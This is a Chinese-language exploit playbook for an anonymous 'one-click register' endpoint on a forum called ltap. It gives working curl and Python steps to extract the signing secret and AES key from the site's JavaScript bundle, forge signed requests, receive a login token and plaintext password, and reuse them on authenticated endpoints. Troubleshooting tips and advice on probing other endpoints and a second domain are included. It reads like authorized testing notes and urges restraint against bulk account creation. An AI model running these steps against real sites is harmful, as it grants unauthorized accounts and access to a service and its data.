# ltap 论坛 /api/oneClickRegisters 匿名空 body 一键发号 → 直接获得登录态

> 归类：unauthorized（匿名接口直接签发登录态）
> 网关形态：timestamp + MD5(timestamp+SECRET) 签名头 + AES 响应信封（常量全部硬编码在前端 bundle）

## 0. 一句话原理

「一键注册」接口只做了**请求签名**（证明请求来自自家前端），却没有**人工校验/限频/会话要求**。因此任何人拿前端包里那个常量算出 sign，发一个空 JSON 过去，服务端就真的建一个用户，并把 `token / username / password` 用 AES 信封返回。该 token 是完整登录态，可直接打 `/api/userAssets`、`/api/memberDetails` 等需登录接口。

价值点：不是「能注册小号」，而是**零成本批量拿到合法登录态**，用于后续越权、业务接口验证。

## 1. 前置条件

- 目标可达，无需账号 / Cookie / 验证码。
- 需要两个前端常量（都从站点自己的 JS 里抠，属于公开信息）：
  - `SIGN_SECRET`：签名盐，形如 32 位 hex；
  - `AES_KEY` / `AES_IV`：响应信封的解密参数。
- `timestamp` 必须是**秒级**当前时间（毫秒会签名失败）。
- `sign = md5(timestamp + SIGN_SECRET)`，**小写**。

### 1.1 从前端 bundle 抠常量

```bash
curl -sS --noproxy '*' "https://<HOST>/" -o idx.html
JS=$(grep -oE 'src="[^"]*index\.[0-9a-f]+\.js"' idx.html | head -1 | sed 's/src="//;s/"//')
curl -sS --noproxy '*' "https://<HOST>${JS}" -o app.js

grep -oE '[0-9a-f]{32}' app.js | sort -u | head        # 候选 SIGN_SECRET
grep -oE '(aes|AES)[^,;]{0,80}' app.js | head           # 找 key/iv 赋值
grep -oE 'key:"[^"]{8,}"|iv:"[^"]{8,}"' app.js | head
```

## 2. 复现步骤

### 2.1 空 body 发号

```bash
TS=$(date +%s)
SIGN=$(printf "%s" "${TS}${SIGN_SECRET}" | md5sum | cut -d' ' -f1)

curl -sS --noproxy '*' -X POST "https://<HOST>/api/oneClickRegisters" \
  -H 'Content-Type: application/json' \
  -H "timestamp: ${TS}" -H "sign: ${SIGN}" \
  --data '{}' -o reg.json

# 期望（data 为 AES 密文）
# {"code":200,"msg":"success","data":{"suffix":"...","data":"<AES>"}}
```

### 2.2 解密拿 token

```bash
# data.data 为 base64 密文；算法 AES-256-CBC + PKCS7，key/iv 取 1.1 所得
python3 - <<'PY'
import json,base64
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad
j=json.load(open('reg.json'))
ct=base64.b64decode(j['data']['data'])
pt=unpad(AES.new(KEY, AES.MODE_CBC, IV).decrypt(ct),16)
print(json.loads(pt))
PY
```

期望明文：

```json
{"token":"<TOKEN>","vip_domain":"http://<内网或同族域名>:8999",
 "login_member_id":<ID>,"username":"<用户名>","password":"<明文口令>"}
```

### 2.3 用 token 读登录态数据（闭环验证）

```bash
TS=$(date +%s); SIGN=$(printf "%s" "${TS}${SIGN_SECRET}" | md5sum | cut -d' ' -f1)
curl -sS --noproxy '*' "https://<HOST>/api/userAssets" \
  -H "timestamp: ${TS}" -H "sign: ${SIGN}" -H "token: <TOKEN>"
# 解密 data → {"id":<ID>,"jewel_money":0,"gold_money":10000,"vip_grade_id":0,"is_vip":false}

curl -sS --noproxy '*' "https://<HOST>/api/memberDetails" \
  -H "timestamp: ${TS}" -H "sign: ${SIGN}" -H "token: <TOKEN>"
# 解密 data → {"id":<ID>,"username":"<用户名>","created_at":"<刚刚的时间>"}
```

`created_at` 是刚刚的时间 ⇒ 证明这个账号是本次现场创建的，不是捡到的旧 token。

## 3. 判据

1. `POST /api/oneClickRegisters` body `{}` 返回 `code=200`，data 解密出 `token` 与 `login_member_id`；
2. 该 token 能通过需登录的 `/api/userAssets`、`/api/memberDetails`（返回自身账户字段，`created_at` 为请求时刻）；
3. 不带 `token` 头访问上述接口应有差异（401/未登录/空数据），用于证明 token 是有效凭证而非接口本身全开放。

## 4. 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| `{"msg":"签名错误"}` / 403 | sign 算错：确认 SECRET、timestamp 为秒级、md5 输出小写无换行 |
| sign 对但 body 被拒（400/参数错误） | 换 `{}` 为平台代号，如 `{"platform":"ins"}`、`{"from":"h5"}`、`{"channel":1}` |
| data 解密乱码 / padding 错 | key/iv 取错（包里可能有多份 aes 常量，取 index.*.js 最后一处；也可能 AES-128-CBC，试 16 字节 key） |
| 429 / 请求过快 | 该接口有限频；间隔 ≥30s，只做 1 次验证，不批量 |
| 返回 code=200 但 token 为空 | 服务已关闭一键注册或需带设备指纹头（从 bundle 里找 deviceId/fingerprint 字段） |

## 5. 边界与注意

- **不要批量发号**：本手法只需要 1 个号证明「匿名可获取登录态」；批量建号会污染业务库且触发风控。
- 优先只读接口（userAssets/memberDetails）；改资料、改密码、下单类接口不要在生产上打。
- `password` 是服务端生成的明文口令，入库/汇报时一律脱敏为 `<REDACTED>`。
- 同一套 sign 网关通常覆盖全站 `/api/*`，拿到 SECRET 后即可用同一签名规则测试其它接口的鉴权口径（哪些接口只看 sign 不看 token）。
- 若目标还有 `vip_domain`（另一个域名/端口），可作为下一跳资产，但需先确认归属同一系统。
